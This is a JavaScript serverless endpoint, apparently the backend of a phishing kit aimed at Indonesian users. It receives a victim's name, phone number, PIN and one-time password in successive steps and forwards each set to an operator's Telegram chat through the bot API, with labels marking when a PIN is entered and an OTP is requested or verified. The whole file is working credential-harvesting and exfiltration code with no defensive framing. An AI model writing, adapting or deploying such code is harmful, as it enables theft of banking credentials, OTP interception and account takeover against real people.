// api/send.js  (Vercel Serverless / Next.js Pages Router)

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID   = process.env.TELEGRAM_CHAT_ID;

function formatMessage(data) {
  const { nama, nomor_hp, pin, otp, method, step } = data;

  const labelStep = {
    form:        '📥 DATA FORM MASUK',
    pin:         '🔐 PIN DIMASUKKAN',
    request_otp: '📤 OTP DIMINTA',
    verify_otp:  '✅ OTP DIVERIFIKASI',
  }[step] || '📥 DATA MASUK';

  let msg = `*${labelStep}*\n\n`;
  msg += `👤 Nama    : ${nama || '-'}\n`;
  msg += `📱 No HP   : ${nomor_hp || '-'}\n`;

  if (pin)    msg += `🔑 PIN     : \`${pin}\`\n`;
  if (method) msg += `📨 Metode  : *${method}*\n`;
  if (otp)    msg += `🔢 OTP     : \`${otp}\`\n`;

  msg += `\n🕐 ${new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' })}`;
  return msg;
}

export default async function handler(req, res) {
  // CORS (opsional, kalau frontend beda domain)
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') {
    return res.status(200).end();
  }

  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, message: 'Method not allowed' });
  }

  try {
    const data = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;

    if (!BOT_TOKEN || !CHAT_ID) {
      return res.status(500).json({
        ok: false,
        message: 'Server belum dikonfigurasi (TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID).',
      });
    }

    const text = formatMessage(data);

    const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text,
        parse_mode: 'Markdown',
        disable_web_page_preview: true,
      }),
    });

    const tgJson = await tgRes.json();

    if (!tgJson.ok) {
      console.error('Telegram error:', tgJson);
      return res.status(500).json({ ok: false, message: tgJson.description });
    }

    return res.status(200).json({ ok: true, message: 'Terkirim' });
  } catch (err) {
    console.error('Server error:', err);
    return res.status(500).json({ ok: false, message: err.message });
  }
}
